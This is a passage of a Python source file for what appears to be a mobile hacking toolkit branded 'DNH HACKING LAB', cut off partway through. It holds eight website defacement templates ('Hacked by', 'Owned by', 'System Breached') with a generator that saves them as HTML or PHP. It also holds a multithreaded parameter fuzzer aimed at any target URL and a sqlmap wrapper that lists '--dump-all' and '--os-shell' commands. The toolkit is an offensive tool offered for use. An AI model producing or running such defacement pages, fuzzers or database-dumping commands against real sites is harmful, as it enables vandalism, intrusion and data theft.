.sub{{font-size:clamp(.6rem,2.3vw,.95rem);color:#080;letter-spacing:.4em;text-transform:uppercase}}
</style></head><body>
<div class="stage">{avatar}<h1>{hacker}</h1><p>{message}</p>
<div class="sub">DNH HACKING LAB · {date}</div></div></body></html>"""

TPL_RED_SKULL = """<!DOCTYPE html>
<html lang="en"><head><meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover">
<title>Hacked by {hacker}</title>
<style>
*{{margin:0;padding:0;box-sizing:border-box}}
html,body{{width:100%;height:100%;overflow:hidden}}
body{{min-height:100dvh;display:grid;place-items:center;background:radial-gradient(circle,#2a0000 0%,#000 70%);color:#ff1a1a;font-family:'Courier New',monospace;text-align:center;padding:clamp(15px,4vw,40px);position:relative}}
body::before{{content:'';position:fixed;inset:0;background:repeating-linear-gradient(0deg,transparent,transparent 3px,rgba(255,0,0,.05) 3px,rgba(255,0,0,.05) 4px);pointer-events:none;z-index:0;animation:flick 4s infinite}}
@keyframes flick{{0%,100%{{opacity:.3}}50%{{opacity:.8}}}}
.stage{{position:relative;z-index:1;display:flex;flex-direction:column;align-items:center;justify-content:center;max-width:min(90vw,900px);gap:clamp(12px,2.5vh,28px)}}
.skull{{font-size:clamp(3rem,14vw,8rem);line-height:1;filter:drop-shadow(0 0 30px #ff0000);animation:pulse 1.4s infinite}}
@keyframes pulse{{0%,100%{{transform:scale(1);opacity:1}}50%{{transform:scale(1.12);opacity:.75}}}}
.avatar-wrap{{width:clamp(90px,18vw,180px);height:clamp(90px,18vw,180px);border-radius:50%;padding:4px;background:conic-gradient(from 0deg,#ff0000,#600,#ff0000);animation:spin 5s linear infinite;filter:drop-shadow(0 0 25px #f00)}}
.avatar{{width:100%;height:100%;border-radius:50%;object-fit:cover;background:#000}}
@keyframes spin{{to{{transform:rotate(360deg)}}}}
h1{{font-size:clamp(2.4rem,13vw,9rem);line-height:1;letter-spacing:clamp(1px,.6vw,6px);font-weight:900;text-transform:uppercase;background:linear-gradient(180deg,#fff,#ff1a1a 45%,#400);-webkit-background-clip:text;background-clip:text;color:transparent;filter:drop-shadow(0 0 25px #f00);animation:shake .18s infinite}}
@keyframes shake{{0%,100%{{transform:translate(0)}}25%{{transform:translate(-2px,1px)}}50%{{transform:translate(2px,-1px)}}75%{{transform:translate(-1px,-2px)}}}}
p{{font-size:clamp(1rem,4vw,1.7rem);color:#fff;font-weight:bold;letter-spacing:clamp(1px,.3vw,3px);line-height:1.5;max-width:80ch}}
.sub{{font-size:clamp(.6rem,2.3vw,.95rem);color:#ff5555;letter-spacing:.4em;text-transform:uppercase;border-top:2px solid #ff0000;padding-top:14px}}
</style></head><body>
<div class="stage"><div class="skull">☠️</div>{avatar}
<h1>{hacker}</h1><p>{message}</p>
<div class="sub">DNH HACKING LAB · {date}</div></div></body></html>"""

TPL_ANONYMOUS = """<!DOCTYPE html>
<html lang="en"><head><meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover">
<title>We are {hacker}</title>
<style>
*{{margin:0;padding:0;box-sizing:border-box}}
html,body{{width:100%;height:100%;overflow:hidden}}
body{{min-height:100dvh;display:grid;place-items:center;background:#000;color:#00ff00;font-family:'Courier New',monospace;text-align:center;padding:clamp(15px,4vw,40px);position:relative}}
body::before{{content:'';position:fixed;inset:0;background:repeating-linear-gradient(0deg,transparent,transparent 3px,rgba(0,255,0,.06) 3px,rgba(0,255,0,.06) 4px);z-index:0}}
body::after{{content:'';position:fixed;inset:0;background:radial-gradient(circle at 50% 50%,transparent 30%,#000 90%);z-index:0}}
.stage{{position:relative;z-index:2;display:flex;flex-direction:column;align-items:center;justify-content:center;max-width:min(90vw,900px);gap:clamp(12px,2.5vh,28px)}}
.mask{{font-size:clamp(3rem,14vw,8rem);filter:drop-shadow(0 0 30px #00ff00)}}
.avatar-wrap{{width:clamp(90px,18vw,180px);height:clamp(90px,18vw,180px);border-radius:50%;padding:4px;background:conic-gradient(from 0deg,#00ff00,#060,#00ff00);animation:spin 6s linear infinite;filter:drop-shadow(0 0 20px #0f0)}}
.avatar{{width:100%;height:100%;border-radius:50%;object-fit:cover;background:#000}}
@keyframes spin{{to{{transform:rotate(360deg)}}}}
h1{{font-size:clamp(2rem,9vw,6rem);line-height:1;letter-spacing:clamp(1px,.4vw,4px);font-weight:900;text-transform:uppercase;color:#00ff00;text-shadow:0 0 25px #00ff00,0 0 50px #060;animation:blink 1.5s infinite}}
@keyframes blink{{50%{{opacity:.7}}}}
p{{font-size:clamp(.95rem,3.5vw,1.6rem);color:#fff;max-width:80ch;line-height:1.5}}
.sub{{font-size:clamp(.6rem,2.3vw,.95rem);color:#0a0;letter-spacing:.4em;text-transform:uppercase}}
</style></head><body>
<div class="stage"><div class="mask">👤</div>{avatar}
<h1>WE ARE {hacker}</h1><p>{message}</p>
<div class="sub">DNH HACKING LAB · {date}</div></div></body></html>"""

TPL_CYBERPUNK = """<!DOCTYPE html>
<html lang="en"><head><meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover">
<title>System Breached by {hacker}</title>
<style>
*{{margin:0;padding:0;box-sizing:border-box}}
html,body{{width:100%;height:100%;overflow:hidden}}
body{{min-height:100dvh;display:grid;place-items:center;background:radial-gradient(circle at 30% 30%,#150025,#000 70%);color:#fcee0a;font-family:'Courier New',monospace;text-align:center;padding:clamp(15px,4vw,40px);position:relative}}
body::before{{content:'';position:fixed;inset:0;background-image:linear-gradient(rgba(252,238,10,.08) 1px,transparent 1px),linear-gradient(90deg,rgba(252,238,10,.08) 1px,transparent 1px);background-size:50px 50px;z-index:0}}
.stage{{position:relative;z-index:2;display:flex;flex-direction:column;align-items:center;justify-content:center;max-width:min(90vw,900px);gap:clamp(12px,2.5vh,28px);padding:clamp(20px,5vw,50px);border:3px solid #00f0ff;box-shadow:0 0 30px #00f0ff,inset 0 0 30px rgba(0,240,255,.15);clip-path:polygon(20px 0,100% 0,100% calc(100% - 20px),calc(100% - 20px) 100%,0 100%,0 20px)}}
.avatar-wrap{{width:clamp(90px,18vw,180px);height:clamp(90px,18vw,180px);border-radius:50%;padding:4px;background:conic-gradient(from 0deg,#fcee0a,#00f0ff,#ff003c,#fcee0a);animation:spin 5s linear infinite;filter:drop-shadow(0 0 25px #fcee0a)}}
.avatar{{width:100%;height:100%;border-radius:50%;object-fit:cover;background:#000}}
@keyframes spin{{to{{transform:rotate(360deg)}}}}
h1{{font-size:clamp(2.2rem,10vw,7rem);line-height:1;letter-spacing:clamp(2px,1vw,10px);font-weight:900;text-transform:uppercase;color:#fcee0a;text-shadow:4px 4px 0 #ff003c,-2px -2px 0 #00f0ff;animation:glitch 3s infinite}}
@keyframes glitch{{0%,100%{{text-shadow:4px 4px 0 #ff003c,-2px -2px 0 #00f0ff}}50%{{text-shadow:-4px 2px 0 #ff003c,2px -2px 0 #00f0ff}}}}
p{{font-size:clamp(.95rem,3.5vw,1.6rem);color:#00f0ff;text-shadow:0 0 8px #00f0ff;max-width:80ch;line-height:1.5}}
.sub{{font-size:clamp(.6rem,2.3vw,.95rem);color:#ff003c;letter-spacing:.4em;text-transform:uppercase}}
</style></head><body>
<div class="stage">{avatar}<h1>{hacker}</h1><p>{message}</p>
<div class="sub">DNH HACKING LAB · {date}</div></div></body></html>"""

TPL_HACKER_TERMINAL = """<!DOCTYPE html>
<html lang="en"><head><meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover">
<title>Compromised by {hacker}</title>
<style>
*{{margin:0;padding:0;box-sizing:border-box}}
html,body{{width:100%;min-height:100dvh;background:#0a0a0a;color:#00ff41;font-family:'Courier New',monospace;overflow-x:hidden}}
body{{display:grid;place-items:center;padding:clamp(15px,4vw,40px)}}
.term{{width:100%;max-width:min(95vw,860px);border:2px solid #00ff41;box-shadow:0 0 40px #00ff41,inset 0 0 30px rgba(0,255,65,.1);border-radius:10px;overflow:hidden;background:#000}}
.bar{{background:#00ff41;color:#000;padding:10px 16px;font-weight:bold;display:flex;justify-content:space-between;align-items:center;font-size:clamp(.8rem,2.5vw,1rem)}}
.dots span{{display:inline-block;width:12px;height:12px;border-radius:50%;margin-left:6px}}
.d1{{background:#ff5f56}}.d2{{background:#ffbd2e}}.d3{{background:#27c93f}}
.body{{padding:clamp(20px,5vw,45px);display:flex;flex-direction:column;align-items:flex-start;gap:14px}}
.body p{{line-height:1.6;font-size:clamp(.85rem,3vw,1.1rem)}}
.avatar-wrap{{width:clamp(80px,15vw,120px);height:clamp(80px,15vw,120px);border-radius:50%;padding:3px;background:conic-gradient(from 0deg,#00ff41,#060,#00ff41);animation:spin 6s linear infinite;filter:drop-shadow(0 0 15px #00ff41);align-self:center}}
.avatar{{width:100%;height:100%;border-radius:50%;object-fit:cover;background:#000}}
@keyframes spin{{to{{transform:rotate(360deg)}}}}
h1{{font-size:clamp(1.7rem,7vw,3.2rem);letter-spacing:clamp(1px,.4vw,4px);text-transform:uppercase;text-shadow:0 0 20px #00ff41;animation:blink 1.2s infinite;align-self:center;text-align:center;width:100%}}
@keyframes blink{{50%{{opacity:.55}}}}
.msg{{font-size:clamp(.95rem,3.3vw,1.4rem);color:#fff;align-self:center;text-align:center;width:100%}}
.sub{{color:#0a0;font-size:clamp(.6rem,2.3vw,.9rem);letter-spacing:.3em;text-transform:uppercase;margin-top:20px;border-top:1px dashed #00ff41;padding-top:15px;align-self:center;text-align:center;width:100%}}
.prompt::before{{content:'root@target:~# ';color:#ff5f56;font-weight:bold}}
</style></head><body>
<div class="term">
<div class="bar"><span>dnh@matrix · session active</span><div class="dots">
<span class="d1"></span><span class="d2"></span><span class="d3"></span></div></div>
<div class="body">
<p class="prompt">system breach successful</p>
{avatar}<h1>{hacker}</h1>
<p class="msg">{message}</p>
<div class="sub">DNH HACKING LAB · {date}</div>
</div></div></body></html>"""

TPL_GHOST_GRID = """<!DOCTYPE html>
<html lang="en"><head><meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover">
<title>Owned by {hacker}</title>
<style>
*{{margin:0;padding:0;box-sizing:border-box}}
html,body{{width:100%;height:100%;overflow:hidden}}
body{{min-height:100dvh;display:grid;place-items:center;background:#000;color:#fff;font-family:'Courier New',monospace;text-align:center;padding:clamp(15px,4vw,40px);position:relative}}
.grid{{position:fixed;inset:0;z-index:0;background-image:linear-gradient(rgba(0,255,65,.18) 1px,transparent 1px),linear-gradient(90deg,rgba(0,255,65,.18) 1px,transparent 1px);background-size:44px 44px;animation:moveGrid 25s linear infinite}}
@keyframes moveGrid{{from{{background-position:0 0}}to{{background-position:44px 44px}}}}
body::after{{content:'';position:fixed;inset:0;background:radial-gradient(circle at 50% 50%,transparent 25%,#000 85%);z-index:1;pointer-events:none}}
.content{{position:relative;z-index:2;display:flex;flex-direction:column;align-items:center;justify-content:center;max-width:min(90vw,900px);gap:clamp(12px,2.5vh,28px)}}
.avatar-wrap{{width:clamp(90px,18vw,180px);height:clamp(90px,18vw,180px);border-radius:50%;padding:4px;background:conic-gradient(from 0deg,#00ff41,#0ff,#f0f,#00ff41);animation:spin 5s linear infinite;filter:drop-shadow(0 0 25px #00ff41)}}
.avatar{{width:100%;height:100%;border-radius:50%;object-fit:cover;background:#000}}
@keyframes spin{{to{{transform:rotate(360deg)}}}}
h1{{font-size:clamp(2.2rem,11vw,8rem);line-height:1;letter-spacing:clamp(2px,.8vw,8px);font-weight:900;text-transform:uppercase;color:#00ff41;text-shadow:0 0 25px #00ff41,0 0 60px #00ff41;animation:glitch 3s infinite}}
@keyframes glitch{{0%,100%{{text-shadow:0 0 25px #00ff41,0 0 60px #00ff41}}25%{{text-shadow:4px 0 #ff003c,-4px 0 #00f0ff}}50%{{text-shadow:-4px 0 #ff003c,4px 0 #00f0ff}}75%{{text-shadow:3px 0 #00f0ff,-3px 0 #ff003c}}}}
p{{font-size:clamp(.95rem,3.5vw,1.6rem);color:#fff;text-shadow:0 0 10px #00ff41;max-width:80ch;line-height:1.5}}
.sub{{font-size:clamp(.6rem,2.3vw,.95rem);color:#0a0;letter-spacing:.4em;text-transform:uppercase}}
</style></head><body>
<div class="grid"></div>
<div class="content">{avatar}<h1>{hacker}</h1><p>{message}</p>
<div class="sub">DNH HACKING LAB · {date}</div></div></body></html>"""

TEMPLATES = {
    "1": ("Neon Green", TPL_NEON_GREEN),
    "2": ("Matrix Rain", TPL_MATRIX),
    "3": ("Green Glitch", TPL_GLITCH),
    "4": ("Red Skull", TPL_RED_SKULL),
    "5": ("Anonymous", TPL_ANONYMOUS),
    "6": ("Cyberpunk", TPL_CYBERPUNK),
    "7": ("Hacker Terminal", TPL_HACKER_TERMINAL),
    "8": ("Ghost Grid", TPL_GHOST_GRID),
}

def tool_deface_maker():
    _header("DEFACE PAGE MAKER • PRO")
    print(f"{Y}[i]{D} HTML/PHP page generator for YOUR OWN site / lab.\n")
    print(f"{BG}Select style:{D}")
    for k, (name, _) in TEMPLATES.items():
        print(f"  {G}[{k}]{D} {name}")
    style = ask(f"\nStyle [1-{len(TEMPLATES)}]: ") or "1"
    if style not in TEMPLATES:
        style = "1"
    name, tpl = TEMPLATES[style]

    hacker = ask("Your handle: ") or "DNH"
    message = ask("Message: ") or "Owned by DNH"
    img_url = ask("Image URL (ibb/catbox/Enter=skip): ").strip()

    # ---- PHP or HTML ----
    print(f"\n{BG}File format:{D}")
    print(f"  {G}[1]{D} HTML  (default)")
    print(f"  {G}[2]{D} PHP")
    fmt = ask("Format [Enter=HTML]: ").strip().lower()
    ext = ".php" if fmt in ("2", "php") else ".html"

    fname = ask(f"Filename [index{ext}]: ") or f"index{ext}"
    if not fname.lower().endswith((".html", ".htm", ".php")):
        fname += ext

    avatar_html = ""
    if img_url:
        avatar_html = f'<img class="avatar" src="{img_url}" alt="avatar" onerror="this.style.display=\'none\'">'

    html = tpl.format(
        hacker=hacker,
        message=message,
        date=datetime.now().strftime("%Y-%m-%d %H:%M"),
        avatar=avatar_html,
    )

    download_dir = None
    for candidate in (
        "/sdcard/Download",
        "/storage/emulated/0/Download",
        os.path.expanduser("~/storage/downloads"),
        os.path.expanduser("~/storage/shared/Download"),
        os.path.expanduser("~/Download"),
        os.getcwd(),
    ):
        try:
            os.makedirs(candidate, exist_ok=True)
            testfile = os.path.join(candidate, ".dnh_write_test")
            with open(testfile, "w") as _t:
                _t.write("x")
            os.remove(testfile)
            download_dir = candidate
            break
        except Exception:
            continue

    if not download_dir:
        download_dir = os.getcwd()

    # ---- auto-increment if file exists ----
    base_name, ext_part = os.path.splitext(fname)
    if not ext_part:
        ext_part = ext
        fname = base_name + ext_part
        base_name, ext_part = os.path.splitext(fname)

    save_path = os.path.join(download_dir, fname)
    counter = 1
    final_name = fname
    while os.path.exists(save_path):
        final_name = f"{base_name}-{counter}{ext_part}"
        save_path = os.path.join(download_dir, final_name)
        counter += 1

    with open(save_path, "w", encoding="utf-8") as f:
        f.write(html)

    print(f"\n{G}[✓]{D} Style   : {name}")
    print(f"{G}[✓]{D} Format  : {ext[1:].upper()}")
    print(f"{G}[✓]{D} Image   : {img_url if img_url else 'skipped'}")
    print(f"{G}[✓]{D} Saved   : {save_path}")
    print(f"{Y}[i]{D} Your Deface File Was Downloaded in Your Device.")
    _pause()
    
# ============================================================
#   PARAMETER FINDER  •  NATIVE  •  FAST  •  v3.7  •  ACCURATE
# ============================================================
COMMON_PARAMS = [
    # --- core ---
    "id", "page", "search", "q", "query", "s", "keyword", "keywords",
    "cat", "category", "category_id", "cat_id", "product", "product_id",
    "item", "item_id", "pid", "uid", "user", "user_id", "username",
    "email", "mail", "name", "first_name", "last_name", "file", "filename",
    "path", "dir", "folder", "url", "link", "redirect", "redirect_url",
    "return", "next", "goto", "callback", "action", "do", "cmd", "command",
    "exec", "run", "debug", "test", "lang", "language", "locale", "country",
    "region", "city", "zip", "postal", "phone", "mobile", "token", "auth",
    "api_key", "apikey", "key", "secret", "password", "pass", "pwd", "hash",
    "session", "sid", "csrf", "csrf_token", "_token", "nonce", "type",
    "format", "output", "view", "mode", "method", "filter", "sort", "order",
    "limit", "offset", "start", "end", "from", "to", "date", "time",
    "year", "month", "day", "version", "v", "ver", "ip", "host", "domain",
    "hostname", "server", "port", "proto", "protocol", "r", "u", "t", "p",
    "a", "b", "c", "d", "e", "f", "g", "h", "i", "j", "k", "l", "m",
    "n", "o", "x", "y", "z", "data", "value", "val", "input", "content",
    "text", "body", "msg", "message", "title", "subject", "comment",
    "note", "notes", "desc", "description", "tag", "tags", "label",
    "group", "role", "level", "perm", "permission", "access", "admin",
    "config", "setting", "settings", "option", "options", "flag", "state",
    "status", "code", "err", "error", "return_url", "returnurl", "ref",
    "referer", "referrer", "src", "source", "target", "dest",
    "destination", "webhook", "notify", "alert", "report", "export",
    "import", "download", "upload", "attach", "attachment", "img",
    "image", "pic", "photo", "avatar", "icon", "css", "js", "html",
    "xml", "json", "csv", "pdf", "doc", "txt", "lang_code", "currency",
    "price", "amount", "qty", "quantity", "count", "total", "num",
    "number", "index", "idx", "row", "col", "column", "field", "table",
    "db", "database", "schema", "table_name", "column_name", "query_id",
    "sql", "where", "select", "insert", "update", "delete", "op",
    "operation", "func", "function", "method_name", "class", "module",
    "plugin", "template", "theme", "skin", "layout", "widget", "block",
    "component", "section", "area", "zone", "region_id", "page_id",
    "post_id", "comment_id", "topic_id", "thread_id", "forum_id",
    "board_id", "article_id", "news_id", "event_id", "order_id",
    "invoice_id", "customer_id", "client_id", "account_id", "company_id",
    "org_id", "store_id", "shop_id", "branch_id", "location_id", "lat",
    "lon", "lng", "latitude", "longitude", "geo", "map", "zoom",
    # --- extended / arjun-inspired ---
    "act", "ad", "album", "alt", "amount", "api", "app", "args", "article",
    "attachment_id", "auth_token", "banner", "bid", "blog", "book", "box",
    "brand", "btn", "cache", "cal", "campaign", "card", "cat_name",
    "channel", "char", "check", "city_id", "click", "client", "cmd_id",
    "code_id", "color", "com", "comment_body", "config_id", "contact",
    "content_id", "context", "cookie", "coords", "create", "cron", "crop",
    "csrfmiddlewaretoken", "ctx", "custom", "data_id", "db_id", "default",
    "del", "delete_id", "detail", "device", "dir_id", "display", "domain_id",
    "draft", "edit", "el", "element", "entry", "entry_id", "event",
    "export_id", "ext", "feed", "field_id", "file_id", "file_name",
    "file_path", "file_url", "filter_id", "folder_id", "font", "form",
    "form_id", "frame", "gallery", "get", "group_id", "hash_id", "height",
    "help", "host_id", "id_key", "image_id", "img_id", "include", "info",
    "input_id", "ip_addr", "item_name", "job", "job_id", "key_id", "lang_id",
    "layout_id", "link_id", "list", "list_id", "load", "log", "login",
    "logout", "mail_id", "make", "map_id", "mark", "match", "media",
    "media_id", "menu", "menu_id", "meta", "method_id", "mime", "mode_id",
    "model", "module_id", "name_id", "nav", "node", "node_id", "notify_id",
    "obj", "object", "object_id", "open", "opt", "order_by", "orderby",
    "output_id", "owner", "owner_id", "p_id", "pack", "pack_id", "param",
    "parent", "parent_id", "parse", "part", "partner", "pass_id", "path_id",
    "pay", "payment", "photo_id", "pid_key", "plugin_id", "post", "pref",
    "prefix", "preview", "print", "private", "process", "prod_id", "profile",
    "profile_id", "public", "purchase", "query_id_key", "rand", "rate",
    "rating", "read", "ref_id", "refer", "region_name", "related", "reply",
    "reply_id", "reset", "result", "ret", "review", "review_id", "root",
    "route", "row_id", "rpc", "s_id", "sample", "save", "scope", "search_id",
    "sec", "secret_key", "section_id", "select_id", "send", "service",
    "session_id", "set", "setting_id", "show", "sign", "signature", "size",
    "slug", "sort_by", "sortby", "sp", "spec", "sql_id", "staff", "stage",
    "start_date", "stat", "step", "store", "style", "sub", "submit",
    "subscribe", "suffix", "sys", "tab", "table_id", "task", "task_id",
    "team", "team_id", "temp", "test_id", "text_id", "thread", "ticket",
    "ticket_id", "tid", "time_id", "timestamp", "token_id", "topic",
    "total_id", "trace", "track", "type_id", "uid_key", "uname", "unit",
    "update", "uri", "user_name", "userid", "uuid", "val_id", "validate",
    "var", "vendor", "video", "video_id", "view_id", "viewer", "vote",
    "vote_id", "web", "weight", "width", "word", "work", "year_id",
    "zipcode", "zone_id", "access_token", "api_token", "client_id",
    "client_secret", "grant_type", "refresh_token", "scope_id",
    "state_id", "code_challenge", "code_verifier", "redirect_uri",
    "response_type", "nonce_id", "claim", "claims", "assertion",
    "saml", "saml_response", "sso", "sso_token", "jwt", "jwt_token",
    "bearer", "authorization", "x_api_key", "x_auth_token", "sig",
    "hmac", "timestamp_id", "expires", "expiry", "ttl", "realm",
    "scope_name", "audience", "issuer", "subject_id", "aud", "iss",
    "sub_id", "jti", "alg", "kid", "enc", "zip_id", "compression",
    "encoding", "charset", "content_type", "accept", "accept_language",
    "user_agent", "referer_url", "origin", "x_requested_with",
    "x_forwarded_for", "x_real_ip", "forwarded", "via", "pragma",
    "cache_control", "if_none_match", "if_modified_since", "range",
    "content_range", "etag", "last_modified", "location", "set_cookie",
    "cookie_id", "sessionid", "phpsessid", "jsessionid", "asp_sessionid",
    "aspsessionid", "cfid", "cftoken", "laravel_session", "xsrf_token",
    "wp_nonce", "wpnonce", "wp_http_referer", "wordpress_logged_in",
    "comment_author", "comment_email", "comment_url", "author", "email_id",
]

def _pf_baseline(session, url, method="GET", post_data=None):
    try:
        h = _get_random_headers()
        if method == "GET":
            r = session.get(url, headers=h, timeout=12, verify=False, allow_redirects=False)
        elif method == "POST":
            r = session.post(url, data=post_data or {}, headers=h, timeout=12, verify=False, allow_redirects=False)
        else:
            h = dict(h); h["Content-Type"] = "application/json"
            r = session.post(url, json=post_data or {}, headers=h, timeout=12, verify=False, allow_redirects=False)
        return r.status_code, len(r.content), r.text
    except Exception:
        return None, None, ""

def _pf_probe(session, base_url, param, method="GET", post_data=None):
    try:
        h = _get_random_headers()
        marker = random.randint(100000, 999999)
        probe_val = f"dnh{marker}"
        if method == "GET":
            parsed = urlparse(base_url)
            existing = parse_qs(parsed.query)
            existing[param] = [probe_val]
            new_q = urlencode(existing, doseq=True)
            test_url = urlunparse(parsed._replace(query=new_q))
            r = session.get(test_url, headers=h, timeout=12, verify=False, allow_redirects=False)
        elif method == "POST":
            data = dict(post_data or {})
            data[param] = probe_val
            r = session.post(base_url, data=data, headers=h, timeout=12, verify=False, allow_redirects=False)
        else:
            data = dict(post_data or {})
            data[param] = probe_val
            h = dict(h); h["Content-Type"] = "application/json"
            r = session.post(base_url, json=data, headers=h, timeout=12, verify=False, allow_redirects=False)
        reflected = probe_val in r.text
        return (param, reflected, len(r.content), r.status_code)
    except Exception:
        return (param, False, None, None)

def tool_parameter_finder():
    _header("PARAMETER FINDER  •  v3.7  •  ACCURATE")

    raw = ask("Target URL: ")
    if not raw:
        return
    if not raw.startswith(("http://", "https://")):
        raw = "https://" + raw
    base = raw.rstrip("/")

    print(f"\n{BG}Method:{D}")
    print(f"  {G}[1]{D} GET  (query params)")
    print(f"  {G}[2]{D} POST (form data)")
    print(f"  {G}[3]{D} JSON (application/json)")
    method_ch = ask("Method [1-3, default 1]: ") or "1"
    method = {"1": "GET", "2": "POST", "3": "JSON"}.get(method_ch, "GET")

    post_data = {}
    if method in ("POST", "JSON"):
        print(f"\n{Y}[i]{D} Base POST data (key=value&key2=val2). Leave empty to probe fresh.")
        raw_post = ask("Base POST data [empty]: ")
        if raw_post:
            for pair in raw_post.split("&"):
                if "=" in pair:
                    k, v = pair.split("=", 1)
                    post_data[k.strip()] = v.strip()

    params = list(COMMON_PARAMS)
    # dedupe
    seen = set(); clean = []
    for p in params:
        if p and p not in seen:
            seen.add(p); clean.append(p)
    params = clean
    print(f"\n{Y}[i]{D} Using built-in wordlist ({len(params)} params)")

    try:
        workers_in = ask("Workers [default 80]: ")
        workers = int(workers_in) if workers_in else 80
        workers = max(10, min(workers, 200))
    except ValueError:
        workers = 80

    session = requests.Session()
    adapter = HTTPAdapter(pool_connections=workers + 20, pool_maxsize=workers + 20, max_retries=0)
    session.mount("http://", adapter)
    session.mount("https://", adapter)

    print(f"\n{G}[*]{D} Method  : {method}")
    print(f"{G}[*]{D} Target  : {base}")
    print(f"{G}[*]{D} Params  : {len(params)}")
    print(f"{G}[*]{D} Workers : {workers}")
    print(f"{G}[*]{D} Fetching baseline...\n")

    base_status, base_size, base_text = _pf_baseline(
        session, base, method=method, post_data=post_data
    )
    if base_status is None:
        print(f"{R}[!]{D} Baseline request failed. Check target.")
        _pause(); return
    print(f"{G}[✓]{D} Baseline: status={base_status}, size={base_size} bytes")

    found = []
    done = {"n": 0}
    lock = threading.Lock()
    stop = threading.Event()
    t0 = time.time()

    def worker(param):
        if stop.is_set():
            return None
        return _pf_probe(session, base, param, method=method, post_data=post_data)

    try:
        with concurrent.futures.ThreadPoolExecutor(max_workers=workers) as ex:
            futures = {ex.submit(worker, p): p for p in params}
            for f in concurrent.futures.as_completed(futures):
                if stop.is_set():
                    break
                try:
                    res = f.result()
                except Exception:
                    res = None
                if not res:
                    continue
                name, reflected, size, status = res
                with lock:
                    done["n"] += 1
                    if size is None or status is None:
                        continue
                    size_delta = abs(size - (base_size or 0))
                    reasons = []
                    # strict check: only real signal
                    if reflected:
                        reasons.append("reflected")
                    if base_status and status != base_status:
                        reasons.append(f"status {base_status}->{status}")
                    if size_delta >= 30:  # strict threshold to avoid noise
                        reasons.append(f"size {base_size}->{size}")
                    if reasons:
                        found.append((name, ", ".join(reasons)))
                        print(f"  {BG}[+]{D} {name}   {Y}({', '.join(reasons)}){D}")
                    if done["n"] % 25 == 0:
                        sys.stdout.write(
                            f"\r{G}[*]{D} {done['n']}/{len(params)} probed "
                            f"| Found: {len(found)}   ")
                        sys.stdout.flush()
    except KeyboardInterrupt:
        stop.set()
        print(f"\n{Y}[!]{D} Stopped by user.")
    finally:
        session.close()

    dt = time.time() - t0
    sys.stdout.write("\r" + " " * 90 + "\r")
    sys.stdout.flush()

    # Final clean report (Admin Finder style)
    print(f"\n{BG}╔══ FOUND PARAMETERS ══╗{D}")
    if found:
        for name, reason in sorted(found):
            print(f"  {G}[+]{D} {name}   {Y}({reason}){D}")
        if ask("\nSave results to file? (y/n) [n]: ").lower() == "y":
            fn = ask("Filename [params.txt]: ") or "params.txt"
            try:
                with open(fn, "w", encoding="utf-8") as f:
                    for name, reason in sorted(found):
                        f.write(f"{name}\t{reason}\n")
                print(f"{G}[✓]{D} Saved to {os.path.abspath(fn)}")
            except Exception as e:
                print(f"{R}[!]{D} {e}")
    else:
        print(f"  {Y}No parameters discovered.{D}")
    print(f"\n{G}[✓]{D} {len(found)} found / {done['n']} probed in {dt:.1f}s")

    _pause()

# ============================================================
#   TOOL HELPERS
# ============================================================
def _has_cmd(cmd):
    return shutil.which(cmd.split()[0]) is not None

def _run(cmd):
    print(f"\n{G}[*] Running:{D} {C}{cmd}{D}\n")
    try:
        r = subprocess.run(cmd, shell=True)
        if r.returncode != 0:
            print(f"\n{Y}[i]{D} Exited with code {r.returncode}")
    except KeyboardInterrupt:
        print(f"\n{Y}[!]{D} Interrupted by user.")
    except Exception as e:
        print(f"\n{R}[!]{D} Error: {e}")
    _pause()

def _ensure_install(name, check, install):
    if _has_cmd(check):
        return True
    print(f"\n{Y}[!]{D} {name} not installed.")
    print(f"{Y}[i]{D} Install command: {C}{install}{D}")
    if ask("Install now? (y/n): ").lower() != "y":
        return False
    print(f"\n{G}[*]{D} Installing {name}...")
    try:
        subprocess.run(install, shell=True, check=True)
        print(f"\n{G}[✓]{D} {name} installed.")
        return True
    except subprocess.CalledProcessError as e:
        print(f"\n{R}[!]{D} Install failed (exit {e.returncode}).")
        return False

def _ensure_go():
    if _has_cmd("go"):
        return True
    print(f"\n{Y}[!]{D} Go compiler not installed.")
    if ask("Install Go? (y/n): ").lower() != "y":
        return False
    try:
        subprocess.run("pkg install -y golang", shell=True, check=True)
        return True
    except Exception:
        return False

def _install_go_tool(name, go_pkg):
    if not _ensure_go(): return False
    print(f"\n{G}[*]{D} Installing {name} (via Go)...")
    cmd = (f"go install {go_pkg} && "
           f"cp $HOME/go/bin/{name} $PREFIX/bin/ 2>/dev/null || true")
    try:
        subprocess.run(cmd, shell=True, check=True)
        return _has_cmd(name)
    except Exception:
        return False

def _simple_tool(name, check_cmd, install_cmd, examples, actions):
    _header(f"{name.upper()} • TOOL")
    if check_cmd and not _ensure_install(name, check_cmd, install_cmd):
        return
    print(f"{BG}Common commands:{D}\n")
    for cmd, desc in examples:
        print(f"  {C}{cmd}{D}    {Y}{desc}{D}")
    print(f"\n{BG}Options:{D}")
    for key, desc, _, _ in actions:
        print(f"  {G}[{key}]{D} {desc}")
    print(f"  {R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    for key, desc, template, placeholders in actions:
        if ch == key:
            cmd = template
            for ph in placeholders:
                v = ask(f"{ph}: ")
                if not v: return
                cmd = cmd.replace("{" + ph + "}", v, 1)
            _run(cmd)
            return
    print(f"{R}Invalid.{D}")
    time.sleep(0.6)

# ============================================================
#   TOOLS
# ============================================================
def tool_sqlmap():
    _header("SQLMAP • SQL INJECTION SCANNER")
    if not _ensure_install("SQLMap", "sqlmap", "pip install sqlmap"): return
    print(f"{BG}Examples:{D}")
    print(f"  {C}sqlmap -u \"http://t.com/p.php?id=1\"{D}    {Y}basic scan{D}")
    print(f"  {C}sqlmap -u \"URL\" --dbs{D}                    {Y}list DBs{D}")
    print(f"  {C}sqlmap -u \"URL\" --dump-all{D}               {Y}dump everything{D}")
    print(f"  {C}sqlmap -r request.txt{D}                     {Y}from file{D}")
    print(f"  {C}sqlmap -u \"URL\" --os-shell{D}               {Y}OS shell{D}\n")
    print(f"  {G}[1]{D} Basic scan")
    print(f"  {G}[2]{D} List databases")
    print(f"  {G}[3]{D} Dump all")
